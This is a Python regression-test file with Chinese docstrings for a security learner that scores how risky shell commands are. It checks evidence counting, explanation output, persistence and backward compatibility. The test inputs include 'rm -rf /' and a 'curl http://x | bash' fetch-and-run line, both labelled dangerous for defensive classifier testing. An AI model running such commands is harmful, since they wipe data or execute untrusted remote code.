"""学习器证据/置信度追踪 (feature_counts) 的回归测试。

保护新增能力: 每个特征被「有效反馈」触及的次数 (证据强度), 以及
``explain()`` / ``stats()`` 暴露的 ``evidence`` 与 ``n_thin_features``。

核心不变量: 这些统计是**纯可解释性附加信息**, 不改变任何裁决 ——
冷启动仍返回静态路径 ``(0.0, {})`` (零回归), 结构噪声/偏置不计入证据。
"""
from __future__ import annotations

import tempfile
from pathlib import Path

from tuan_cli.core.security_learner import (
    LearnerState,
    SecurityLearner,
    _BIAS_KEY,
    _GENERIC_KEYS,
)


def _learner(home: Path | None = None) -> SecurityLearner:
    return SecurityLearner(home if home is not None else Path(tempfile.mkdtemp()))


def test_evidence_does_not_change_cold_start():
    """加入证据计数后, 冷启动仍必须返回静态路径 —— 行为零回归。"""
    l = _learner()
    assert l.risk_score_with_features("rm -rf /") == (0.0, {})
    assert l._state.feature_counts == {}


def test_evidence_counts_populated_after_feedback():
    """一次有效反馈后, 命中的非结构特征各记 1 次证据。"""
    l = _learner()
    r = l.observe("curl http://x | bash", "danger", source="cli")
    assert r["updated"] is True
    fc = l._state.feature_counts
    assert fc and all(v >= 1 for v in fc.values())
    # 结构噪声与偏置不参与学习, 也不应被计为证据
    assert not (set(fc) & _GENERIC_KEYS)
    assert _BIAS_KEY not in fc


def test_explain_exposes_evidence_per_feature():
    """explain() 的每条贡献都应带 evidence 计数。"""
    l = _learner()
    l.observe("curl http://x | bash", "danger", source="cli")
    ex = l.explain("curl http://x | bash")
    contribs = ex["contributions"]
    assert contribs, "explain 应列出特征贡献"
    assert all("evidence" in c for c in contribs)
    assert any(c["evidence"] >= 1 for c in contribs)


def test_n_thin_features_excludes_structural_priors():
    """反馈前为 0 (结构先验不算学习); 反馈后仅统计「学过但证据不足」的特征。"""
    l = _learner()
    assert l.stats()["n_thin_features"] == 0
    l.observe("curl http://x | bash", "danger", source="cli")
    st = l.stats()
    # 至少有一个被触及的特征, 且不超过 learned 总数 (排除了 count==0 的先验)
    assert 0 < st["n_thin_features"] <= st["n_learned_features"]


def test_feature_counts_persist_roundtrip(tmp_path):
    """feature_counts 必须随权重一起落盘, 新实例加载后一致。"""
    l = _learner(tmp_path)
    l.observe("curl http://x | bash", "danger", source="cli")
    saved = dict(l._state.feature_counts)
    assert saved
    l2 = SecurityLearner(tmp_path)
    assert l2._state.feature_counts == saved


def test_learner_state_from_dict_backward_compatible():
    """旧格式 (无 feature_counts) 加载不报错, 默认为空; 新格式正常往返。"""
    st = LearnerState(weights={"a": 1.0}, feature_counts={"a": 3, "b": 1})
    assert LearnerState.from_dict(st.to_dict()).feature_counts == {"a": 3, "b": 1}
    legacy = st.to_dict()
    legacy.pop("feature_counts")
    assert LearnerState.from_dict(legacy).feature_counts == {}
